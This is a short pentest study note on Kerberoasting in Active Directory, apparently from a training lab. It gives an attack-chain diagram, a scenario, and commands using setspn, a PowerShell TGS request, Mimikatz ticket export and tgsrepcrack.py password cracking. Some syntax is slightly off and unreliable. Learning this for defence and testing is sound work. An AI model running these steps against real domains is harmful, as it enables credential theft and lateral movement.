### Kerberoasting
```mermaid
flowchart LR
    %% Node Styling
    classDef default fill:#1f2937,stroke:#4b5563,stroke-width:2px,color:#fff;
    classDef primary fill:#7f1d1d,stroke:#ef4444,stroke-width:2px,color:#fff;
    classDef target fill:#1e3a8a,stroke:#3b82f6,stroke-width:2px,color:#fff;

    A[Reconnaissance] --> B[Enumeration]
    B --> C[Local Privilege Escalation]
    C --> D[Admin Reconnaissance]
    D --> E[Lateral Movement]
    E --> F[Domain Admin]
    F --> G[Cross-Domain]
    G --> H[Persistence]

    %% Apply highlight classes
    class B,F target;
    class E primary;
```
> Kerberoasting allows an attacker with low-privilege domain access to request Kerberos TGS tickets for Service Principal Names (SPNs), crack those hashes offline, and gain valid credentials for service accounts to move laterally to other hosts or services. TGS is encrypted with `service account creds`, brute force and get the plaintext creds. The compromised employee has the TGT already.

#### Scenario
- SQL Server installed in the AD
- SQL service created and registered/set with SPN (Service Principle name) at the DC to enable kerberos authentication
- User accounts have SPNs registered on their name
- Find user account used as service account `Get-NetUser SPN`
- We now need `PowerView` to carry out further ops

```sh
setspn -T cyberwarfare.corp -Q */* #check all the SPNs on the domain
## TGS request
Add-Type -AssemblyName System.IdentityModel
# Provide SPN value
New-Object System.IdentityModel.Token.KerberosRequestorSecurityToken -ArgumentList "HTTP/post-....cyberwarfare.corp"
# Now TGS is in memory
klist #check ticket in memory
Invoke-Mimikatz -Command '" Kerberos::list/export "' #export ticket using mimikatz
python.exe .\tgsrepcrack.py \passwords.txt .\Ticket.kirbi #crack the ticket
```
